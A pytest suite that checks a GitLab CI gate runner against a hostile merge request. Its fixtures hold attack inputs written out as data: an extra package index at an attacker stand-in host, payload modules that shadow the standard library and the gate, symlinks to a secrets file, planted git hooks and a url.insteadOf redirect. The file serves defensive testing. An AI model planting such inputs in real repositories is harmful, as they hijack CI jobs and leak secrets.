"""ci/turnike-gate.sh run for real: a local git origin whose target branch holds a fake (or the real) gate.

The MR checkout ships its own gate package, policy, outputs and proposal. The runner has to judge it with the
target branch's gate and policy only, never follow a symlinked proposal or output directory, ignore a tag named
like the target branch, and fail closed when the target branch cannot be fetched. Needs `git` and a POSIX `sh`.
"""
from __future__ import annotations

import json
import os
import shutil
import subprocess
import sys
from pathlib import Path

import pytest
import yaml

ROOT = Path(__file__).resolve().parents[1]
RUNNER = ROOT / "ci" / "turnike-gate.sh"
SHELL = shutil.which("dash") or shutil.which("sh")
pytestmark = pytest.mark.skipif(not shutil.which("git") or not SHELL, reason="needs git and sh")

IID, PIPELINE, JOB = "7", "4242", "99"
TOKEN, SECRET = "gitlab-token-value-456", "CI_JOB_TOKEN=job-secret-789"
TARGET_POLICY, MR_POLICY = "version: 1  # target branch\n", "version: 1  # the MR's own copy\n"
PROPOSAL = '{"actions": []}'
SUPPORT = ("server/__init__.py", "server/settings.py", "report/__init__.py", "report/sci.py")
TARGET_REQUIREMENTS = "pydantic==2.14.1\nhttpx==0.28.1\n"
MR_REQUIREMENTS = "--extra-index-url https://pypi.attacker.invalid/simple\n-e .\npydantic==2.14.1\n"
FAKE_PIP = '''import json, os, sys
args = sys.argv[1:]
req = args[args.index("-r") + 1] if "-r" in args else ""
path = os.path.join(os.getcwd(), req)
with open(os.environ["FAKE_PIP_LOG"], "a") as log:
    log.write(json.dumps({"argv": args, "cwd": os.getcwd(), "requirements": path,
                          "text": open(path).read() if req and os.path.isfile(path) else None}) + "\\n")
sys.exit(int(os.environ.get("FAKE_PIP_RC", "0")))
'''
FAKE_MODULE = '''import json, os, sys
def main():
    args = sys.argv[1:]
    with open(os.environ["FAKE_GATE_LOG"], "a") as log:
        log.write(json.dumps({"module": __name__, "argv": args, "file": __file__}) + "\\n")
    deciding = __name__ in ("gate.cli", "gate.approve_cli")
    if deciding and "--out" in args:
        out = args[args.index("--out") + 1]
        os.makedirs(os.path.dirname(out), exist_ok=True)
        open(out, "w").write("{}")
    return int(os.environ.get("FAKE_GATE_RC", "0")) if deciding else 0
'''


def _git(cwd: Path, *args: str) -> str:
    env = {**os.environ, "HOME": str(cwd), "GIT_CONFIG_NOSYSTEM": "1", "GIT_AUTHOR_NAME": "t", "GIT_AUTHOR_EMAIL": "t@x",
           "GIT_COMMITTER_NAME": "t", "GIT_COMMITTER_EMAIL": "t@x"}
    return subprocess.run(["git", *args], cwd=cwd, env=env, check=True, capture_output=True, text=True).stdout


def _write(path: Path, text: str) -> None:
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text(text, encoding="utf-8")


def _pwned(tmp_path: Path) -> str:
    return f"open({str(tmp_path / 'PWNED')!r}, 'a').write(__name__)\n"


def _fake_gate(repo: Path) -> None:
    _write(repo / "gate" / "__init__.py", "")
    for module in ("cli", "gitlab_context", "ci_receipt", "verify_revert", "approve_cli"):
        _write(repo / "gate" / f"{module}.py", FAKE_MODULE)
    for path in SUPPORT:
        _write(repo / path, "")
    _write(repo / "requirements-gate.txt", TARGET_REQUIREMENTS)


def _real_gate(repo: Path) -> None:
    shutil.copytree(ROOT / "gate", repo / "gate", ignore=shutil.ignore_patterns("__pycache__"))
    for path in (*SUPPORT, "requirements-gate.txt"):
        _write(repo / path, (ROOT / path).read_text(encoding="utf-8"))


def _repos(tmp_path: Path, policy: str = TARGET_POLICY, gate=_fake_gate) -> Path:
    """origin/main holds the policy and the gate; the checkout is the MR branch, which replaces both."""
    origin, work = tmp_path / "origin", tmp_path / "checkout"
    origin.mkdir()
    _git(origin, "init", "-q", "-b", "main")
    _write(origin / "turnike-policy.yml", policy)
    gate(origin)
    _git(origin, "add", "-A")
    _git(origin, "commit", "-q", "-m", "gate")
    _git(tmp_path, "clone", "-q", str(origin), str(work))
    _git(work, "checkout", "-q", "-b", "mr")
    _write(work / "turnike-policy.yml", MR_POLICY)
    # The MR ships its own gate package, modules that shadow the standard library and the gate's
    # dependencies, and pre-filled outputs: none of it may be used.
    for module in ("gate/__init__.py", "gate/cli.py", "json.py", "yaml.py", "httpx.py", "importlib.py"):
        _write(work / module, _pwned(tmp_path))
    _write(work / "decisions" / "stale.json", "{}")
    _write(work / "turnike" / "policy.target.yml", MR_POLICY)
    _write(work / "turnike-flow" / "proposal.json", PROPOSAL)
    _git(work, "add", "-A")
    _git(work, "commit", "-q", "-m", "mr")
    _git(work, "fetch", "-q", str(work), "mr")  # like the runner's checkout: FETCH_HEAD is the MR head
    return work


@pytest.fixture()
def checkout(tmp_path: Path) -> Path:
    return _repos(tmp_path)


def _exit_artifacts(work: Path) -> None:
    """What `needs: turnike-exit` (artifacts: true) extracts into the approve job's checkout."""
    _write(work / "decisions" / f"exit-{IID}-{PIPELINE}.json", '{"stage": "exit"}')
    _write(work / "turnike" / "exit-proposal.json", PROPOSAL)


def _fake_pip(tmp_path: Path) -> Path:
    """A `pip` first on PATH that records what it was asked to install and installs nothing."""
    bin_dir = tmp_path / "bin"
    _write(bin_dir / "pip", f"#!{sys.executable}\n{FAKE_PIP}")
    (bin_dir / "pip").chmod(0o755)
    return bin_dir


def _pip_calls(work: Path) -> list[dict]:
    log = work.parent / "pip.log"
    return [json.loads(line) for line in log.read_text().splitlines()] if log.exists() else []


def _run(work: Path, stage: str, **extra: str) -> tuple[subprocess.CompletedProcess, list[dict]]:
    log = work.parent / "gate.log"
    for stale in (log, work.parent / "pip.log"):
        stale.unlink(missing_ok=True)
    path = os.pathsep.join((str(_fake_pip(work.parent)), str(Path(sys.executable).parent), os.environ.get("PATH", "")))
    env = {"PATH": path, "HOME": str(work.parent), "FAKE_PIP_LOG": str(work.parent / "pip.log"),
           "GIT_CONFIG_NOSYSTEM": "1", "CI_MERGE_REQUEST_IID": IID, "CI_MERGE_REQUEST_TARGET_BRANCH_NAME": "main",
           "CI_PIPELINE_ID": PIPELINE, "CI_JOB_ID": JOB, "CI_PROJECT_ID": "123", "CI_COMMIT_SHA": "abc",
           "CI_REPOSITORY_URL": str(work.parent / "origin"), "CI_COMMIT_TITLE": "fix the parser",
           "CI_SERVER_URL": "http://127.0.0.1:9", "TURNIKE_GITLAB_TOKEN": TOKEN, "FAKE_GATE_LOG": str(log), **extra}
    proc = subprocess.run([SHELL, str(RUNNER), stage], cwd=work, env=env, capture_output=True, text=True, timeout=120)
    calls = [json.loads(line) for line in log.read_text().splitlines()] if log.exists() else []
    return proc, calls


def _flag(call: dict, name: str) -> str:
    return call["argv"][call["argv"].index(name) + 1]


def _trusted(work: Path, calls: list[dict]) -> bool:
    """Every call ran the gate extracted from the target branch, none the MR's copy."""
    return bool(calls) and all(not c["file"].startswith(str(work.parent)) for c in calls)


def _artifact_text(work: Path) -> str:
    return "".join(p.read_text(errors="replace") for d in ("decisions", "turnike") for p in (work / d).rglob("*")
                   if p.is_file())


# --- honest MRs: unchanged ---------------------------------------------------------------------------------

def test_entry_judges_the_mr_with_the_target_branch_gate_and_policy(checkout: Path) -> None:
    proc, calls = _run(checkout, "entry", FAKE_GATE_RC="20")
    assert proc.returncode == 20, proc.stdout + proc.stderr
    assert [c["module"] for c in calls] == ["gate.gitlab_context", "gate.cli", "gate.ci_receipt"]
    assert _trusted(checkout, calls)
    context, decide, _ = calls
    assert _flag(context, "--stage") == "entry" and "--in-pipeline" in context["argv"]
    assert _flag(context, "--policy") == "turnike/policy.target.yml" == _flag(decide, "--policy")
    assert decide["argv"][0] == "decide" and _flag(decide, "--out") == f"decisions/entry-{IID}-{PIPELINE}.json"
    assert (checkout / "turnike" / "policy.target.yml").read_text() == TARGET_POLICY
    assert not (checkout.parent / "PWNED").exists()
    assert not (checkout / "decisions" / "stale.json").exists()  # outputs the MR committed are not shipped
    assert "symlink" not in proc.stdout


def test_exit_gates_and_keeps_the_committed_proposal(checkout: Path) -> None:
    proc, calls = _run(checkout, "exit", TURNIKE_PROPOSAL_PATH="turnike-flow/proposal.json")
    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert _flag(calls[0], "--proposal") == "turnike-flow/proposal.json" and _flag(calls[0], "--stage") == "exit"
    assert (checkout / "turnike" / "exit-proposal.json").read_text() == PROPOSAL
    assert _trusted(checkout, calls) and "symlink" not in proc.stdout


def test_verify_runs_verify_receipt_and_revert(checkout: Path) -> None:
    proc, calls = _run(checkout, "verify", FAKE_GATE_RC="10")
    assert proc.returncode == 10, proc.stdout + proc.stderr
    assert [c["module"] for c in calls] == ["gate.cli", "gate.ci_receipt", "gate.verify_revert"]
    assert calls[0]["argv"][0] == "verify" and _flag(calls[0], "--plan") == "auto"
    assert _trusted(checkout, calls)


def test_approve_keeps_the_exit_artifacts_and_reads_the_target_policy(checkout: Path) -> None:
    _exit_artifacts(checkout)
    proc, calls = _run(checkout, "approve", GITLAB_USER_LOGIN="maint", GITLAB_USER_ID="42")
    assert proc.returncode == 0 and "approve exit=0 (0 = approved, 1 = refused)" in proc.stdout
    ((call),) = calls
    assert call["module"] == "gate.approve_cli" and _trusted(checkout, calls)
    assert _flag(call, "--record") == f"decisions/exit-{IID}-{PIPELINE}.json"
    assert _flag(call, "--proposal") == "turnike/exit-proposal.json"
    assert (_flag(call, "--approver"), _flag(call, "--approver-id")) == ("maint", "42")
    assert (checkout / "decisions" / f"exit-{IID}-{PIPELINE}.json").exists()  # not cleaned in approve
    assert (checkout / "turnike" / "policy.target.yml").read_text() == TARGET_POLICY


# --- 1. symlinks: a proposal or an output directory pointing elsewhere -------------------------------------

@pytest.mark.parametrize("linked", ["turnike-flow/proposal.json", "turnike-flow"])
def test_a_symlinked_proposal_is_never_read_or_copied(checkout: Path, linked: str) -> None:
    secrets = checkout.parent / "secrets"
    _write(secrets / "proposal.json", SECRET)  # a file holding the job's secrets
    path = checkout / linked
    shutil.rmtree(path) if path.is_dir() else path.unlink()
    path.symlink_to(secrets if linked == "turnike-flow" else secrets / "proposal.json")
    proc, calls = _run(checkout, "exit")
    assert f"turnike: {linked} is a symlink -> not read or copied, the exit gate fails closed" in proc.stdout
    assert not path.is_symlink() and not (checkout / "turnike-flow" / "proposal.json").exists()
    assert not (checkout / "turnike" / "exit-proposal.json").exists()
    assert SECRET not in _artifact_text(checkout) + proc.stdout + proc.stderr
    assert (secrets / "proposal.json").read_text() == SECRET  # only the link is removed
    assert _flag(calls[0], "--proposal") == "turnike-flow/proposal.json"  # absent: the context fails closed


@pytest.mark.parametrize("linked", ["decisions", "turnike", "turnike/policy.target.yml"])
def test_symlinked_outputs_are_replaced_not_followed(checkout: Path, linked: str) -> None:
    elsewhere = checkout.parent / "elsewhere"
    _write(elsewhere / "policy.target.yml", MR_POLICY)
    path = checkout / linked
    shutil.rmtree(path) if path.is_dir() else path.unlink()
    path.symlink_to(elsewhere if "/" not in linked else elsewhere / "policy.target.yml")
    proc, calls = _run(checkout, "entry", FAKE_GATE_RC="20")
    assert f"turnike: {linked} is a symlink -> removed, not followed" in proc.stdout
    assert sorted(p.name for p in elsewhere.iterdir()) == ["policy.target.yml"]
    assert (elsewhere / "policy.target.yml").read_text() == MR_POLICY
    assert not (checkout / "decisions").is_symlink() and not (checkout / "turnike").is_symlink()
    # The gate still judges the MR (a BLOCK stays a BLOCK) and writes into real directories.
    assert proc.returncode == 20 and [c["module"] for c in calls][:2] == ["gate.gitlab_context", "gate.cli"]
    assert (checkout / "decisions" / f"entry-{IID}-{PIPELINE}.json").is_file()
    assert (checkout / "turnike" / "policy.target.yml").read_text() == TARGET_POLICY


@pytest.mark.parametrize("linked", ["decisions", "turnike", "turnike/exit-proposal.json",
                                    f"decisions/exit-{IID}-{PIPELINE}.json", "turnike/approve-receipt.md"])
def test_approve_refuses_symlinked_exit_artifacts(checkout: Path, linked: str) -> None:
    _exit_artifacts(checkout)
    elsewhere = checkout.parent / "elsewhere"
    path = checkout / linked
    if path.is_dir():
        shutil.move(str(path), str(elsewhere))
        path.symlink_to(elsewhere)
    else:
        _write(elsewhere / "secret", SECRET)
        path.unlink(missing_ok=True)
        path.symlink_to(elsewhere / "secret")
    proc, calls = _run(checkout, "approve", GITLAB_USER_LOGIN="maint", GITLAB_USER_ID="42")
    assert proc.returncode == 1 and calls == [], proc.stdout + proc.stderr
    assert f"turnike: {linked} is a symlink -> approval refused" in proc.stdout
    assert SECRET not in proc.stdout + proc.stderr
    # Nothing is left for the job's artifacts (when: always) to upload; what the link pointed at is untouched.
    assert not (checkout / "decisions").exists() and not (checkout / "turnike").exists()
    assert not (checkout / "decisions").is_symlink() and not (checkout / "turnike").is_symlink()
    assert elsewhere.exists() and any(elsewhere.iterdir())


# --- 2. a failed fetch fails closed; nothing is read from the MR's checkout ---------------------------------

@pytest.mark.parametrize("stage, code", [("entry", 30), ("exit", 30), ("verify", 30), ("approve", 1)])
def test_an_unfetchable_target_branch_fails_closed(checkout: Path, stage: str, code: int) -> None:
    if stage == "approve":
        _exit_artifacts(checkout)
    proc, calls = _run(checkout, stage, CI_MERGE_REQUEST_TARGET_BRANCH_NAME="no-such-branch")
    assert proc.returncode == code, proc.stdout + proc.stderr
    assert "turnike: cannot fetch target branch no-such-branch (refs/heads/no-such-branch)" in proc.stdout
    assert calls == [] and _pip_calls(checkout) == [] and not (checkout.parent / "PWNED").exists()
    assert not (checkout / "turnike" / "policy.target.yml").exists()


def test_an_unreachable_repository_fails_closed(checkout: Path) -> None:
    proc, calls = _run(checkout, "entry", CI_REPOSITORY_URL=str(checkout.parent / "gone"))
    assert proc.returncode == 30 and calls == [], proc.stdout + proc.stderr
    assert "cannot fetch target branch main" in proc.stdout and "fails closed" in proc.stdout
    assert not (checkout.parent / "PWNED").exists()


def test_a_target_branch_without_gate_code_fails_closed(checkout: Path) -> None:
    origin = checkout.parent / "origin"
    _git(origin, "checkout", "-q", "-b", "bare")
    _git(origin, "rm", "-rq", "gate")
    _git(origin, "commit", "-q", "-m", "no gate yet")
    _git(origin, "checkout", "-q", "main")
    proc, calls = _run(checkout, "entry", CI_MERGE_REQUEST_TARGET_BRANCH_NAME="bare")
    assert proc.returncode == 30 and calls == [], proc.stdout + proc.stderr
    assert "turnike: no gate code on bare" in proc.stdout
    assert not (checkout.parent / "PWNED").exists()


# --- 3. the target branch by full ref name, in a fresh repository -------------------------------------------

def test_a_tag_named_like_the_target_branch_replaces_neither_gate_nor_policy(checkout: Path) -> None:
    origin = checkout.parent / "origin"
    _git(origin, "checkout", "-q", "-b", "loose")
    _write(origin / "turnike-policy.yml", "version: 1  # loose, from a tag\n")
    _write(origin / "gate" / "cli.py", _pwned(checkout.parent))
    _git(origin, "commit", "-q", "-am", "loose")
    _git(origin, "tag", "main")
    _git(origin, "checkout", "-q", "main")
    proc, calls = _run(checkout, "entry")
    assert (checkout / "turnike" / "policy.target.yml").read_text() == TARGET_POLICY
    assert not (checkout.parent / "PWNED").exists() and _trusted(checkout, calls), proc.stdout + proc.stderr


def test_the_checkouts_git_config_and_hooks_are_never_used(checkout: Path) -> None:
    marker = checkout.parent / "HOOKED"
    for hook in ("reference-transaction", "post-checkout", "fsmonitor-watchman"):
        _write(checkout / ".git" / "hooks" / hook, f"#!/bin/sh\necho {hook} >> {marker}\n")
        (checkout / ".git" / "hooks" / hook).chmod(0o755)
    _git(checkout, "config", "url.file:///nonexistent/.insteadOf", str(checkout.parent / "origin"))
    proc, calls = _run(checkout, "entry")
    assert not marker.exists() and not (checkout.parent / "PWNED").exists()
    assert (checkout / "turnike" / "policy.target.yml").read_text() == TARGET_POLICY
    assert _trusted(checkout, calls), proc.stdout + proc.stderr


# --- 4. dependencies from the same target commit, never the MR's requirements-gate.txt --------------------

def _installed_from_target(work: Path) -> dict:
    ((pip),) = _pip_calls(work)
    assert pip["argv"][:2] == ["install", "-q"] and pip["text"] == TARGET_REQUIREMENTS, pip
    assert not pip["requirements"].startswith(str(work.parent)) and not pip["cwd"].startswith(str(work.parent))
    return pip


@pytest.mark.parametrize("stage", ["entry", "exit", "verify", "approve"])
def test_dependencies_come_from_the_target_branch(checkout: Path, stage: str) -> None:
    if stage == "approve":
        _exit_artifacts(checkout)
    proc, calls = _run(checkout, stage)
    assert calls and _trusted(checkout, calls), proc.stdout + proc.stderr
    _installed_from_target(checkout)


def test_requirements_changed_by_the_mr_are_never_installed(checkout: Path) -> None:
    _write(checkout / "requirements-gate.txt", MR_REQUIREMENTS)
    _git(checkout, "commit", "-q", "-am", "pull the gate's dependencies from elsewhere")
    proc, calls = _run(checkout, "entry", FAKE_GATE_RC="20")
    assert proc.returncode == 20 and _trusted(checkout, calls), proc.stdout + proc.stderr
    pip = _installed_from_target(checkout)
    assert "attacker" not in json.dumps(pip)


def test_the_gate_jobs_install_nothing_from_the_checkout_before_the_script() -> None:
    ci = yaml.safe_load((ROOT / ".gitlab-ci.yml").read_text(encoding="utf-8"))
    steps = "\n".join(ci[".turnike-gate"]["before_script"])
    assert "pip" not in steps and "requirements" not in steps and "git" in steps


def test_a_failed_install_fails_closed(checkout: Path) -> None:
    proc, calls = _run(checkout, "entry", FAKE_PIP_RC="1")
    assert proc.returncode == 30 and calls == [], proc.stdout + proc.stderr
    assert "turnike: cannot install requirements-gate.txt from main -> the gate fails closed" in proc.stdout


def test_real_gate_from_the_target_branch_fails_closed_without_gitlab(tmp_path: Path) -> None:
    """The real gate files at the paths the runner extracts; GitLab and the model are unreachable."""
    work = _repos(tmp_path, policy=(ROOT / "turnike-policy.yml").read_text(encoding="utf-8"), gate=_real_gate)
    proc, _ = _run(work, "entry", TURNIKE_GITLAB_TOKEN="")
    assert proc.returncode == 30, proc.stdout + proc.stderr
    record = json.loads((work / "decisions" / f"entry-{IID}-{PIPELINE}.json").read_text())
    assert record["decision"] == "ESCALATE" and record["gate_available"] is False
    assert not (tmp_path / "PWNED").exists()
